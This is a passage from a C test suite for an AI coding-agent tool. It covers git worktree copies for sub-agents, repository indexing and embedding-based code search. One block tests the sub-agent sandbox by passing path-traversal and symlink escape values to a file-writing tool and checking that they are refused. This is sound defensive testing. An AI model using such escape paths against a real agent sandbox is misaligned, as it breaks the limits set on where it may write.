             "echo one > a.txt && echo keep > b.txt && echo deep > sub/d.txt && git add -A && git commit -q -m first && "
             "echo dirty >> a.txt && echo fresh > untracked.txt", base);
    CHECK(system(cmd) == 0);
    char repo[1100]; snprintf(repo, sizeof repo, "%s/repo", base);
    CHECK(chdir(repo) == 0);
    char *top = wt_toplevel(), *pre = wt_prefix();
    char real[PATH_MAX]; CHECK(realpath(repo, real) != NULL);
    CHECK(top && !strcmp(top, real)); CHECK(pre && pre[0] == 0);
    char tree[WT_ID], snap[WT_ID], now[WT_ID];
    CHECK(wt_snapshot(top, tree, snap) && strlen(tree) >= 40 && strlen(snap) >= 40);
    CHECK(wt_tree_of_working(top, now) && !strcmp(now, tree));   /* the snapshot touched neither the files nor the index */
    sbuf st; sb_init(&st); { bool intr = false; tools_shell_in(NULL, "git status --porcelain", 30, &st, &intr, NULL, NULL); }
    CHECK(st.data && strstr(st.data, " M a.txt") && strstr(st.data, "?? untracked.txt") && !strstr(st.data, "A "));   /* nothing staged by it */
    sb_free(&st);
    char wdir[1200]; snprintf(wdir, sizeof wdir, "%s/copies/c1", base);
    CHECK(wt_add(top, wdir, snap));
    char path[1300];
    snprintf(path, sizeof path, "%s/untracked.txt", wdir);
    size_t n; char *t = read_whole_file(path, &n, 0);
    CHECK(t && !strcmp(t, "fresh\n")); free(t);   /* an untracked file is in the copy */
    snprintf(cmd, sizeof cmd, "cd %s && echo edited > b.txt && rm sub/d.txt && echo new > added.txt && echo ignored > /dev/null", wdir);
    CHECK(system(cmd) == 0);
    char commit[WT_ID];
    CHECK(wt_commit(wdir, NULL, NULL, NULL, NULL, NULL, NULL, commit) && strlen(commit) >= 40);
    sbuf names; sb_init(&names);
    CHECK(wt_changed(top, snap, commit, &names) == 3);
    CHECK(strstr(names.data, "b.txt\n") && strstr(names.data, "sub/d.txt\n") && strstr(names.data, "added.txt\n"));
    CHECK(wt_apply_check(top, snap, commit, NULL));
    CHECK(wt_apply(top, snap, commit, NULL));
    t = read_whole_file("b.txt", &n, 0); CHECK(t && !strcmp(t, "edited\n")); free(t);
    CHECK(!is_file("sub/d.txt") && is_file("added.txt"));
    t = read_whole_file("a.txt", &n, 0); CHECK(t && !strcmp(t, "one\ndirty\n")); free(t);   /* the user's own uncommitted change is still there */
    /* the same change does not fit twice: nothing is touched */
    sbuf why; sb_init(&why);
    CHECK(!wt_apply_check(top, snap, commit, &why) && why.len > 0);
    CHECK(wt_branch(top, "corbie-sub/test", commit));
    { sbuf o; sb_init(&o); bool intr = false; tools_shell_in(NULL, "git branch --list 'corbie-sub/*'", 30, &o, &intr, NULL, NULL); CHECK(o.data && strstr(o.data, "corbie-sub/test")); sb_free(&o); }
    /* a copy that changed nothing */
    char c2[WT_ID], w2[1200]; snprintf(w2, sizeof w2, "%s/copies/c2", base);
    CHECK(wt_add(top, w2, snap) && wt_commit(w2, NULL, NULL, NULL, NULL, NULL, NULL, c2));
    sb_clear(&names); CHECK(wt_changed(top, snap, c2, &names) == 0);
    wt_remove(top, wdir); wt_remove(top, w2); wt_prune(top);
    CHECK(!is_dir(wdir) && !is_dir(w2));

    /* the repository's own git configuration does not reach a copy's steps: a hook that fails, no a/ b/ prefixes, colour */
    {
        snprintf(cmd, sizeof cmd, "mkdir -p hk && printf '#!/bin/sh\nexit 1\n' > hk/prepare-commit-msg && cp hk/prepare-commit-msg hk/post-checkout && chmod +x hk/* && "
                 "git config core.hooksPath hk && git config diff.noprefix true && git config color.diff always && git config apply.whitespace error");
        CHECK(system(cmd) == 0);
        char w3[1200], c3[WT_ID], gd[1024]; snprintf(w3, sizeof w3, "%s/copies/c3", base);
        CHECK(wt_add(top, w3, snap));                       /* post-checkout fails: not run */
        CHECK(wt_gitdir(w3, gd, sizeof gd) && gd[0] == '/');
        snprintf(cmd, sizeof cmd, "cd %s && echo 'trailing   ' > sub/e.txt && echo out > build.out && echo want > wanted.txt && echo formatted >> untracked.txt", w3);
        CHECK(system(cmd) == 0);
        sbuf left; sb_init(&left);
        char all3[WT_ID]; CHECK(wt_commit(w3, gd, snap, keep_wanted, NULL, &left, all3, c3) && all3[0]);   /* prepare-commit-msg fails: not run either */
        CHECK(left.data && !strcmp(left.data, "build.out\n"));          /* made by a command, not tracked in HEAD: left out */
        sb_clear(&names); CHECK(wt_changed(top, snap, c3, &names) == 3);   /* the user's untracked file, which the snapshot had, is changed, never left out (that would delete it) */
        CHECK(strstr(names.data, "sub/e.txt\n") && strstr(names.data, "wanted.txt\n") && strstr(names.data, "untracked.txt\n") && !strstr(names.data, "build.out"));
        sbuf allnames; sb_init(&allnames); CHECK(wt_changed(top, snap, all3, &allnames) == 4 && strstr(allnames.data, "build.out\n")); sb_free(&allnames);   /* the whole copy is kept */
        CHECK(wt_apply_check(top, snap, c3, NULL) && wt_apply(top, snap, c3, NULL));
        CHECK(is_file("sub/e.txt") && !is_file("e.txt") && is_file("wanted.txt") && !is_file("build.out"));   /* in its folder, though diff.noprefix is on */
        t = read_whole_file("untracked.txt", &n, 0); CHECK(t && !strcmp(t, "fresh\nformatted\n")); free(t);
        wt_remove(top, w3);
        sb_free(&left);
        CHECK(system("git config --unset core.hooksPath && git config --unset diff.noprefix && git config --unset color.diff && git config --unset apply.whitespace") == 0);
    }
    /* a tracked file that matches .gitignore is in the snapshot, as it is in the working tree */
    {
        CHECK(system("printf 'dist/\n' > .gitignore && mkdir -p dist && echo v1 > dist/app.js && git add -f .gitignore dist/app.js && git commit -q -m dist && echo v2 > dist/app.js") == 0);
        char t4[WT_ID], s4[WT_ID], w4[1200]; snprintf(w4, sizeof w4, "%s/copies/c4", base);
        CHECK(wt_snapshot(top, t4, s4) && wt_add(top, w4, s4));
        snprintf(path, sizeof path, "%s/dist/app.js", w4);
        t = read_whole_file(path, &n, 0); CHECK(t && !strcmp(t, "v2\n")); free(t);
        wt_remove(top, w4);
    }
    /* the snapshot reads the disk for a file marked skip-worktree or assume-unchanged, and git's warnings do not pass for ids */
    {
        CHECK(system("echo base > flagged.txt && echo base2 > flagged2.txt && git add flagged.txt flagged2.txt && git commit -q -m flagged && "
                     "git update-index --skip-worktree flagged.txt && git update-index --assume-unchanged flagged2.txt && echo local > flagged.txt && echo local2 > flagged2.txt && "
                     "mkdir -p nested && cd nested && git init -q && git config user.email t@t && git config user.name t && echo x > x && git add x && git commit -q -m x") == 0);
        char t6[WT_ID], s6[WT_ID], w6[1200]; snprintf(w6, sizeof w6, "%s/copies/c6", base);
        CHECK(wt_snapshot(top, t6, s6) && (strlen(s6) == 40 || strlen(s6) == 64));   /* "warning: adding embedded git repository" goes first */
        CHECK(wt_add(top, w6, s6));
        snprintf(path, sizeof path, "%s/flagged.txt", w6); t = read_whole_file(path, &n, 0); CHECK(t && !strcmp(t, "local\n")); free(t);
        snprintf(path, sizeof path, "%s/flagged2.txt", w6); t = read_whole_file(path, &n, 0); CHECK(t && !strcmp(t, "local2\n")); free(t);
        { sbuf o; sb_init(&o); bool intr = false; tools_shell_in(NULL, "git ls-files -v flagged.txt flagged2.txt", 30, &o, &intr, NULL, NULL);
          CHECK(o.data && strstr(o.data, "S flagged.txt") && strstr(o.data, "h flagged2.txt")); sb_free(&o); }   /* the user's flags are theirs still */
        wt_remove(top, w6);
        CHECK(system("git update-index --no-skip-worktree flagged.txt && git update-index --no-assume-unchanged flagged2.txt && rm -rf nested") == 0);
    }
    /* a SHA-256 repository: its ids are 64 digits */
    if (system("git init -q --object-format=sha256 /dev/null/x >/dev/null 2>&1; cd /tmp && d=$(mktemp -d) && git init -q --object-format=sha256 \"$d\" >/dev/null 2>&1; r=$?; rm -rf \"$d\"; exit $r") == 0) {
        char r7[64]; snprintf(r7, sizeof r7, "%s/sha256", base);
        snprintf(cmd, sizeof cmd, "git init -q --object-format=sha256 %s && cd %s && git config user.email t@t && git config user.name t && echo a > a && git add a && git commit -q -m a && echo b > b", r7, r7);
        CHECK(system(cmd) == 0);
        char t7[WT_ID], s7[WT_ID], w7[1200]; snprintf(w7, sizeof w7, "%s/copies/c7", base);
        CHECK(wt_snapshot(r7, t7, s7) && strlen(t7) == 64 && strlen(s7) == 64);
        CHECK(wt_add(r7, w7, s7));
        snprintf(path, sizeof path, "%s/b", w7); CHECK(is_file(path));
        wt_remove(r7, w7);
    }
    /* a sub-agent's writes stay in its copy: a new folder is fine; a link to nothing, its .git and a way out are not */
    {
        char w5[1200]; snprintf(w5, sizeof w5, "%s/copies/c5", base);
        CHECK(wt_add(top, w5, snap));
        char target[1300]; snprintf(target, sizeof target, "%s/outside-target.txt", base);
        char ln[1300]; snprintf(ln, sizeof ln, "%s/dangling", w5);
        CHECK(symlink(target, ln) == 0);
        int mode = g_cfg.mode; g_cfg.mode = MODE_AUTO;
        CHECK(tools_enter_copy(w5, "/nonexistent-project", NULL, NULL, "sub-agent t", true));
        const char *bad[] = { "dangling", ".git", "../escape.txt", "new/../../escape.txt", "/nonexistent-elsewhere/x.txt", NULL };
        for (int k = 0; bad[k]; k++) {
            cJSON *a = cJSON_CreateObject(); cJSON_AddStringToObject(a, "path", bad[k]); cJSON_AddStringToObject(a, "content", "x\n");
            sbuf o; sb_init(&o);
            CHECK(tools_execute("write_file", a, &o) == TOOL_ERROR);
            sb_free(&o); cJSON_Delete(a);
        }
        cJSON *a = cJSON_CreateObject(); cJSON_AddStringToObject(a, "path", "newdir/deep/x.txt"); cJSON_AddStringToObject(a, "content", "x\n");
        sbuf o; sb_init(&o);
        CHECK(tools_execute("write_file", a, &o) == TOOL_OK);
        sb_free(&o); cJSON_Delete(a);
        a = cJSON_CreateObject(); cJSON_AddStringToObject(a, "path", "/nonexistent-project/mapped.txt"); cJSON_AddStringToObject(a, "content", "m\n");
        sb_init(&o);
        CHECK(tools_execute("write_file", a, &o) == TOOL_OK);   /* a path of the project the copy stands for is the copy's */
        sb_free(&o); cJSON_Delete(a);
        tools_leave();
        g_cfg.mode = mode;
        snprintf(path, sizeof path, "%s/newdir/deep/x.txt", w5); CHECK(is_file(path));
        snprintf(path, sizeof path, "%s/mapped.txt", w5); CHECK(is_file(path));
        CHECK(!is_file(target));
        snprintf(path, sizeof path, "%s/escape.txt", base); CHECK(!is_file(path));
        wt_remove(top, w5); wt_prune(top);
    }
    sb_free(&names); sb_free(&why); free(top); free(pre);
    CHECK(chdir(old) == 0);
    snprintf(cmd, sizeof cmd, "rm -rf %s", base); CHECK(system(cmd) == 0);
}

/* ---------- semantic repository intelligence (repo_index.c) ---------- */
static void test_repo_index(void) {
    /* 1. Identifier-aware code tokenizer */
    {
        char *toks[32];
        const char *s = "guardThinking HTTPClient shrink_context v2_parseJSON";
        int n = idx_tokenize_code(s, strlen(s), toks, 32);
        CHECK(n >= 8);
        bool has_guard = false, has_thinking = false, has_http = false, has_client = false, has_shrink = false, has_context = false, has_json = false;
        for (int i = 0; i < n; i++) {
            if (!strcmp(toks[i], "guard")) has_guard = true;
            if (!strcmp(toks[i], "thinking")) has_thinking = true;
            if (!strcmp(toks[i], "http")) has_http = true;
            if (!strcmp(toks[i], "client")) has_client = true;
            if (!strcmp(toks[i], "shrink")) has_shrink = true;
            if (!strcmp(toks[i], "context")) has_context = true;
            if (!strcmp(toks[i], "json")) has_json = true;
            free(toks[i]);
        }
        CHECK(has_guard && has_thinking && has_http && has_client && has_shrink && has_context && has_json);
    }

    /* 2. .gitignore matcher */
    {
        const char *rules = "# comment\n*.o\n!keep.o\nbuild/\n/root.log\n";
        CHECK(idx_gitignore_match(rules, "src/main.o", false));
        CHECK(!idx_gitignore_match(rules, "keep.o", false));
        CHECK(idx_gitignore_match(rules, "build", true));
        CHECK(idx_gitignore_match(rules, "build/out.c", false));
        CHECK(idx_gitignore_match(rules, "root.log", false));
        CHECK(!idx_gitignore_match(rules, "sub/root.log", false));
        CHECK(!idx_gitignore_match(rules, "src/main.c", false));
    }

    /* 3. Multi-language structural scanners */
    {
        sbuf out; sb_init(&out);
        const char *csrc =
            "#include \"foo.h\"\n"
            "#define MAX_BUF 64\n"
            "/* void fake_in_comment(void) { } */\n"
            "typedef struct { int x; } Point;\n"
            "enum Color { RED, BLUE };\n"
            "// Computes distance\n"
            "static int calc_dist(Point a) {\n"
            "    const char *s = \"int fake_in_string() { }\";\n"
            "    return a.x;\n"
            "}\n";
        CHECK(idx_scan_summary("geom.c", csrc, strlen(csrc), &out) == 4);
        CHECK(strstr(out.data, "macro:MAX_BUF::2-2\n"));
        CHECK(strstr(out.data, "type:Point::4-4\n"));
        CHECK(strstr(out.data, "enum:Color::5-5\n"));
        CHECK(strstr(out.data, "func:calc_dist::7-10\n"));
        CHECK(!strstr(out.data, "fake_in_comment") && !strstr(out.data, "fake_in_string"));
        sb_free(&out);

        sb_init(&out);
        const char *pysrc =
            "import os\n"
            "class Engine:\n"
            "    \"\"\"Core engine.\"\"\"\n"
            "    def start(self):\n"
            "        return 1\n"
            "    async def stop(self):\n"
            "        return 0\n"
            "def helper():\n"
            "    # def fake(): pass\n"
            "    return Engine()\n";
        CHECK(idx_scan_summary("engine.py", pysrc, strlen(pysrc), &out) == 4);
        CHECK(strstr(out.data, "type:Engine::2-7\n"));
        CHECK(strstr(out.data, "method:start:Engine:4-5\n"));
        CHECK(strstr(out.data, "method:stop:Engine:6-7\n"));
        CHECK(strstr(out.data, "func:helper::8-10\n"));
        CHECK(!strstr(out.data, "fake"));
        sb_free(&out);

        sb_init(&out);
        const char *tssrc =
            "import { x } from './x';\n"
            "export interface Config {\n"
            "  port: number;\n"
            "}\n"
            "export class Server {\n"
            "  listen(port: number) {\n"
            "    return port;\n"
            "  }\n"
            "}\n"
            "export const buildApp = (cfg: Config) => {\n"
            "  return new Server();\n"
            "};\n";
        CHECK(idx_scan_summary("srv.ts", tssrc, strlen(tssrc), &out) == 4);
        CHECK(strstr(out.data, "type:Config::2-4\n"));
        CHECK(strstr(out.data, "type:Server::5-9\n"));
        CHECK(strstr(out.data, "method:listen:Server:6-8\n"));
        CHECK(strstr(out.data, "func:buildApp::10-12\n"));
        sb_free(&out);

        sb_init(&out);
        const char *rssrc =
            "use std::io;\n"
            "pub struct Cache<'a> { data: &'a str }\n"
            "impl<'a> Cache<'a> {\n"
            "    pub fn get(&self) -> &'a str {\n"
            "        self.data\n"
            "    }\n"
            "}\n"
            "pub fn init_cache() {\n"
            "}\n";
        CHECK(idx_scan_summary("cache.rs", rssrc, strlen(rssrc), &out) == 3);
        CHECK(strstr(out.data, "type:Cache::2-2\n"));
        CHECK(strstr(out.data, "method:get:Cache:4-6\n"));
        CHECK(strstr(out.data, "func:init_cache::8-9\n"));
        sb_free(&out);

        sb_init(&out);
        const char *gosrc =
            "package main\n"
            "type Router struct { n int }\n"
            "func (r *Router) Serve() {\n"
            "    println(r.n)\n"
            "}\n"
            "func main() {\n"
            "}\n";
        CHECK(idx_scan_summary("main.go", gosrc, strlen(gosrc), &out) == 3);
        CHECK(strstr(out.data, "type:Router::2-2\n"));
        CHECK(strstr(out.data, "method:Serve:Router:3-5\n"));
        CHECK(strstr(out.data, "func:main::6-7\n"));
        sb_free(&out);

        sb_init(&out);
        const char *mdsrc =
            "# Title\n"
            "intro\n"
            "```sh\n"
            "# not a heading\n"
            "```\n"
            "## Usage\n"
            "details\n";
        CHECK(idx_scan_summary("README.md", mdsrc, strlen(mdsrc), &out) == 2);
        CHECK(strstr(out.data, "section:Title::1-7\n"));
        CHECK(strstr(out.data, "section:Usage::6-7\n"));
        CHECK(!strstr(out.data, "not a heading"));
        sb_free(&out);
    }

    /* 4. Full multi-file repo: graph, PageRank, BM25, body slices, dirty refresh, atomic cache & tools */
    {
        char tmpl[] = "/tmp/corbie_idx_XXXXXX";
        char *dir = mkdtemp(tmpl);
        CHECK(dir != NULL);
        if (!dir) return;

        char p[512];
        snprintf(p, sizeof p, "%s/.gitignore", dir);
        CHECK(write_whole_file(p, "ignored.c\n", 10) == 0);
        snprintf(p, sizeof p, "%s/ignored.c", dir);
        CHECK(write_whole_file(p, "void ignored_fn(void) {}\n", 25) == 0);
        snprintf(p, sizeof p, "%s/bin.c", dir);
        CHECK(write_whole_file(p, "abc\0def", 7) == 0);

        snprintf(p, sizeof p, "%s/core.c", dir);
        const char *core =
            "// Invalidates prompt cache thinking signatures when prefix changes\n"
            "int guardThinkingCache(int version) {\n"
            "    return version + 1;\n"
            "}\n"
            "int unusedLeaf(void) {\n"
            "    return 42;\n"
            "}\n";
        CHECK(write_whole_file(p, core, strlen(core)) == 0);

        snprintf(p, sizeof p, "%s/app.c", dir);
        const char *app =
            "#include \"core.h\"\n"
            "int handleRequest(int v) {\n"
            "    return guardThinkingCache(v);\n"
            "}\n"
            "int dispatchTurn(int v) {\n"
            "    return handleRequest(v) + guardThinkingCache(v);\n"
            "}\n";
        CHECK(write_whole_file(p, app, strlen(app)) == 0);

        repo_index_clear_cache(dir);
        repo_index *idx = repo_index_open(dir);
        CHECK(idx != NULL);
        idx_stats st; repo_index_stats(idx, &st);
        CHECK(st.files == 2 && st.symbols == 4 && st.edges >= 3);
        CHECK(st.cache_bytes > 0);

        /* Repo map includes core.c & app.c, excludes ignored.c & bin.c */
        char *map = repo_index_map(idx, NULL, 2048);
        CHECK(map && strstr(map, "core.c") && strstr(map, "app.c") && !strstr(map, "ignored.c") && !strstr(map, "bin.c"));
        free(map);

        /* Outline on single file and batched comma-separated files */
        sbuf out; sb_init(&out);
        repo_index_outline(idx, "app.c", 100, &out);
        CHECK(strstr(out.data, "imports: core.h") && strstr(out.data, "handleRequest") && strstr(out.data, "dispatchTurn"));
        sb_free(&out);

        sb_init(&out);
        repo_index_outline(idx, "core.c, app.c", 100, &out);
        CHECK(strstr(out.data, "guardThinkingCache") && strstr(out.data, "handleRequest") && strstr(out.data, "dispatchTurn"));
        sb_free(&out);

        /* Semantic / identifier-split BM25 search (auto-inlines <=8-line bodies without duplicating signature) */
        sb_init(&out);
        repo_index_search(idx, "prompt cache thinking signature", NULL, NULL, 5, &out);
        CHECK(strstr(out.data, "1. guardThinkingCache"));
        CHECK(strstr(out.data, "callers:") && strstr(out.data, "handleRequest"));
        CHECK(strstr(out.data, "     2| int guardThinkingCache(int version) {"));
        CHECK(!strstr(out.data, "\n   int guardThinkingCache(int version)\n"));
        sb_free(&out);

        /* Symbol inspection: body slice + exact call-site lines + optional call_context snippets */
        sb_init(&out);
        repo_index_symbol_ex(idx, "guardThinkingCache", NULL, true, true, 1, &out);
        CHECK(strstr(out.data, "core.c:2-4"));
        CHECK(strstr(out.data, "callers:") && strstr(out.data, "handleRequest (app.c:3)") && strstr(out.data, "dispatchTurn (app.c:6)"));
        CHECK(strstr(out.data, "call site handleRequest (app.c:3):") && strstr(out.data, "     3|     return guardThinkingCache(v);"));
        CHECK(strstr(out.data, "     2| int guardThinkingCache(int version) {"));
        CHECK(strstr(out.data, "     4| }"));
        sb_free(&out);

        /* Incremental dirty refresh after editing core.c */
        const char *core2 =
            "\n\n// Shifted down two lines\n"
            "int guardThinkingCache(int version) {\n"
            "    return version + 99;\n"
            "}\n";
        snprintf(p, sizeof p, "%s/core.c", dir);
        CHECK(write_whole_file(p, core2, strlen(core2)) == 0);
        repo_index_mark_dirty(idx, p);
        sb_init(&out);
        repo_index_symbol(idx, "guardThinkingCache", NULL, true, false, &out);
        CHECK(strstr(out.data, "core.c:4-6") && strstr(out.data, "version + 99"));
        sb_free(&out);

        /* Cache persistence round-trip: reopen reloads cleanly */
        repo_index_free(idx);
        idx = repo_index_open(dir);
        CHECK(idx != NULL);
        repo_index_stats(idx, &st);
        CHECK(st.files == 2 && st.symbols == 3);
        /* Corrupt cache safely falls back to rescan */
        CHECK(write_whole_file(st.cache_path, "BAD!", 4) == 0);
        repo_index_free(idx);
        idx = repo_index_open(dir);
        CHECK(idx != NULL);
        repo_index_stats(idx, &st);
        CHECK(st.files == 2 && st.symbols == 3);

        /* Zero extra code_* schemas in tools_definitions() (index upgrades read_file & grep in place) */
        bool idx_was = g_cfg.index;
        g_cfg.index = true;
        tools_index_set(idx);
        cJSON *defs = tools_definitions();
        char *dtxt = cJSON_PrintUnformatted(defs);
        CHECK(!strstr(dtxt, "\"code_outline\"") && !strstr(dtxt, "\"code_search\"") && !strstr(dtxt, "\"code_symbol\""));
        free(dtxt); cJSON_Delete(defs);

        cJSON *args = cJSON_CreateObject(); cJSON_AddStringToObject(args, "query", "guard thinking");
        sb_init(&out);
        CHECK(tools_execute("code_search", args, &out) == TOOL_OK && strstr(out.data, "guardThinkingCache"));
        sb_free(&out); cJSON_Delete(args);

        args = cJSON_CreateObject(); cJSON_AddStringToObject(args, "name", "dispatchTurn");
        sb_init(&out);
        CHECK(tools_execute("code_symbol", args, &out) == TOOL_OK && strstr(out.data, "callees:") && strstr(out.data, "guardThinkingCache"));
        sb_free(&out); cJSON_Delete(args);

        /* Batched comma-separated code_symbol lookup returns multiple definitions in one call */
        args = cJSON_CreateObject(); cJSON_AddStringToObject(args, "name", "guardThinkingCache, handleRequest");
        sb_init(&out);
        CHECK(tools_execute("code_symbol", args, &out) == TOOL_OK && strstr(out.data, "guardThinkingCache [func]") && strstr(out.data, "handleRequest [func]"));
        sb_free(&out); cJSON_Delete(args);

        /* One-line .c definition beats .h prototype, and cross-language .py symbols do not pollute C callees */
        snprintf(p, sizeof p, "%s/core.h", dir);
        const char *hdr = "void resetTier(void);\n#define COLOR_RED 1\n";
        CHECK(write_whole_file(p, hdr, strlen(hdr)) == 0);
        snprintf(p, sizeof p, "%s/tier.c", dir);
        const char *tierc =
            "#include \"core.h\"\n"
            "void resetTier(void) { int info = COLOR_RED; (void)info; }\n"
            "void useTier(void) { resetTier(); }\n";
        CHECK(write_whole_file(p, tierc, strlen(tierc)) == 0);
        snprintf(p, sizeof p, "%s/helper.py", dir);
        const char *py = "def info():\n    return 1\n";
        CHECK(write_whole_file(p, py, strlen(py)) == 0);
        repo_index_refresh(idx, true);
        sb_init(&out);
        repo_index_symbol(idx, "resetTier", NULL, false, true, &out);
        CHECK(strstr(out.data, "tier.c:2-2") && !strstr(out.data, "core.h:1-1"));
        CHECK(strstr(out.data, "useTier (tier.c:3)"));
        CHECK(!strstr(out.data, "helper.py") && !strstr(out.data, "COLOR_RED"));
        sb_free(&out);

        g_cfg.index = false;
        defs = tools_definitions();
        dtxt = cJSON_PrintUnformatted(defs);
        CHECK(!strstr(dtxt, "\"code_outline\"") && !strstr(dtxt, "\"code_search\"") && !strstr(dtxt, "\"code_symbol\""));
        free(dtxt); cJSON_Delete(defs);
        tools_index_set(NULL);
        g_cfg.index = idx_was;

        repo_index_free(idx);
        repo_index_clear_cache(dir);
        char cmd[600]; snprintf(cmd, sizeof cmd, "rm -rf %s", dir);
        CHECK(system(cmd) == 0);
    }

    /* 5. Phase 2: Reciprocal Rank Fusion (idx_rrf_merge) and embedding parsers */
    {
        int bm25[] = { 10, 20, 30 };
        int vec[]  = { 30, 40, 10, 50 };
        int out_ids[8]; float out_sc[8];
        int n = idx_rrf_merge(bm25, 3, vec, 4, 60, out_ids, out_sc, 8);
        CHECK(n == 5);
        /* 10 (rank 0 + rank 2) and 30 (rank 2 + rank 0) both beat single-list items 20/40 (rank 1) which beat 50 (rank 3) */
        CHECK((out_ids[0] == 10 && out_ids[1] == 30) || (out_ids[0] == 30 && out_ids[1] == 10));
        CHECK(out_sc[0] > out_sc[2] && out_sc[2] >= out_sc[3] && out_sc[3] > out_sc[4] && out_ids[4] == 50);
        CHECK(idx_rrf_merge(NULL, 0, vec, 2, 60, out_ids, NULL, 1) == 1 && out_ids[0] == 30);

        float *vecs = NULL; int dim = 0; char err[256];
        CHECK(ollama_embed_parse("{\"embeddings\":[[3,4],[0,5]]}", 2, &vecs, &dim, err, sizeof err) == 0);
        CHECK(dim == 2 && vecs != NULL);
        CHECK(vecs[0] > 0.59f && vecs[0] < 0.61f && vecs[1] > 0.79f && vecs[1] < 0.81f);   /* L2 normalized [0.6, 0.8] */
        CHECK(vecs[2] == 0.0f && vecs[3] > 0.99f && vecs[3] < 1.01f);                      /* L2 normalized [0.0, 1.0] */
        free(vecs);
        CHECK(ollama_embed_parse("{\"error\":\"model not found\"}", 1, &vecs, &dim, err, sizeof err) != 0 && strstr(err, "model not found"));
        CHECK(ollama_embed_parse("{\"embeddings\":[[1,2]]}", 2, &vecs, &dim, err, sizeof err) != 0);

        /* OpenAI /embeddings parser respects out-of-order "index" */
        CHECK(provider_embed_parse("{\"data\":[{\"index\":1,\"embedding\":[0,2]},{\"index\":0,\"embedding\":[3,4]}]}", 2, &vecs, &dim, err, sizeof err) == 0);
        CHECK(dim == 2 && vecs[0] > 0.59f && vecs[0] < 0.61f && vecs[2] == 0.0f && vecs[3] > 0.99f);
        free(vecs);
        CHECK(provider_embed_parse("{\"data\":[{\"index\":0,\"embedding\":[1]},{\"index\":0,\"embedding\":[2]}]}", 2, &vecs, &dim, err, sizeof err) != 0);
        const char *one = "hello";
        CHECK(provider_embed("anthropic:claude-opus-5", &one, 1, &vecs, &dim, err, sizeof err) != 0 && strstr(err, "embeddings"));
    }
}

static int mock_ci_embed(const char *model, const char *const *inputs, int n,
                         float **vecs_out, int *dim_out, char *err, size_t err_n, void *ud) {
    (void)model; (void)err; (void)err_n;
    int *calls = (int *)ud;
    if (calls) (*calls)++;
    *dim_out = 2;
    float *v = calloc((size_t)n * 2, sizeof(float));
    for (int i = 0; i < n; i++) {
        if (strstr(inputs[i], "verifyBearerJwt") || strstr(inputs[i], "user login authentication")) {
            v[i * 2] = 1.0f; v[i * 2 + 1] = 0.0f;
        } else {
            v[i * 2] = 0.0f; v[i * 2 + 1] = 1.0f;
        }
    }
    *vecs_out = v;
    return 0;
}

static void test_codeindex_lib(void) {
    char tpl[] = "/tmp/cilib_XXXXXX";
    char *dir = mkdtemp(tpl);
    CHECK(dir != NULL);
    if (!dir) return;
    char cdir[512], p[512];
    snprintf(cdir, sizeof cdir, "%s/.cache", dir);
    snprintf(p, sizeof p, "%s/auth.ts", dir);
    const char *ts =
        "export function verifyBearerJwt(tok: string): boolean {\n"
        "  return tok.startsWith(\"eyJ\");\n"
        "}\n"
        "export function renderFooter(): string { return \"ok\"; }\n";
    CHECK(write_whole_file(p, ts, strlen(ts)) == 0);

    int embed_calls = 0;
    ci_options opts = {
        .cache_dir = cdir,
        .embed_model = "mock-embed",
        .embed_fn = mock_ci_embed,
        .embed_ud = &embed_calls,
    };
    codeindex *ci = codeindex_open(dir, &opts);
    CHECK(ci != NULL);
    int nw = 0, re = 0; char err[128] = "";
    CHECK(codeindex_embed_sync(ci, "mock-embed", &nw, &re, err, sizeof err) == 0);
    CHECK(nw == 2 && re == 0 && embed_calls == 1);

    /* Zero-lexical-overlap hybrid search finds verifyBearerJwt via callback */
    char *sr = codeindex_search(ci, "user login authentication", NULL, NULL, 5);
    CHECK(sr && strstr(sr, "hybrid BM25 + embeddings") && strstr(sr, "1. verifyBearerJwt"));
    free(sr);

    /* Direct map, outline, symbol, stats */
    char *mp = codeindex_map(ci, NULL, 1024);
    CHECK(mp && strstr(mp, "auth.ts"));
    free(mp);
    char *sy = codeindex_symbol(ci, "verifyBearerJwt,renderFooter", NULL, true, false);
    CHECK(sy && strstr(sy, "verifyBearerJwt [func]") && strstr(sy, "renderFooter [func]"));
    free(sy);
    ci_stats st; codeindex_stats(ci, &st);
    CHECK(st.files == 1 && st.symbols == 2 && st.embed_count == 2 && strstr(st.cache_path, cdir));

    codeindex_free(ci);
    codeindex_clear_cache(dir, cdir);
    rmdir(cdir);
    unlink(p);
    rmdir(dir);

    /* Tier 2: import-aware call-graph disambiguation + manifest indexing */
    char tpl2[] = "/tmp/cilib2_XXXXXX";
    char *d2 = mkdtemp(tpl2);
    CHECK(d2 != NULL);
    if (!d2) return;
    char pa[512], pb[512], suba[512], subb[512], papp[512], pcargo[512], ppkg[512], pgo[512], pcmake[512], cdir2[512];
    snprintf(cdir2, sizeof cdir2, "%s/.cache", d2);
    snprintf(suba, sizeof suba, "%s/pkg_a", d2); mkdir_p(suba);
    snprintf(subb, sizeof subb, "%s/pkg_b", d2); mkdir_p(subb);
    snprintf(pa, sizeof pa, "%s/pkg_a/store.ts", d2);
    snprintf(pb, sizeof pb, "%s/pkg_b/store.ts", d2);
    snprintf(papp, sizeof papp, "%s/app.ts", d2);
    snprintf(pcargo, sizeof pcargo, "%s/Cargo.toml", d2);
    snprintf(ppkg, sizeof ppkg, "%s/package.json", d2);
    snprintf(pgo, sizeof pgo, "%s/go.mod", d2);
    snprintf(pcmake, sizeof pcmake, "%s/CMakeLists.txt", d2);

    const char *st_src = "export function flush() {\n  return 1;\n}\n";
    const char *app_src = "import { flush } from './pkg_b/store';\nexport function runApp() {\n  return flush();\n}\n";
    const char *cargo_src = "[package]\nname = \"tsdb\"\nversion = \"0.2.0\"\n[dependencies]\nserde = \"1.0.210\"\ntokio = { version = \"1.40\" }\n";
    const char *pkg_src = "{\n  \"name\": \"web\",\n  \"version\": \"1.0.0\",\n  \"scripts\": {\n    \"build\": \"tsc\"\n  },\n  \"dependencies\": {\n    \"express\": \"^4.19.2\"\n  }\n}\n";
    const char *go_src = "module example.com/tsdb\n\ngo 1.23\n\nrequire (\n\tgithub.com/klauspost/compress v1.17.9\n)\n";
    const char *cmake_src = "project(tsdb)\nfind_package(ZLIB REQUIRED)\nadd_executable(tsdb_bin main.c)\n";

    CHECK(write_whole_file(pa, st_src, strlen(st_src)) == 0);
    CHECK(write_whole_file(pb, st_src, strlen(st_src)) == 0);
    CHECK(write_whole_file(papp, app_src, strlen(app_src)) == 0);
    CHECK(write_whole_file(pcargo, cargo_src, strlen(cargo_src)) == 0);
    CHECK(write_whole_file(ppkg, pkg_src, strlen(pkg_src)) == 0);
    CHECK(write_whole_file(pgo, go_src, strlen(go_src)) == 0);
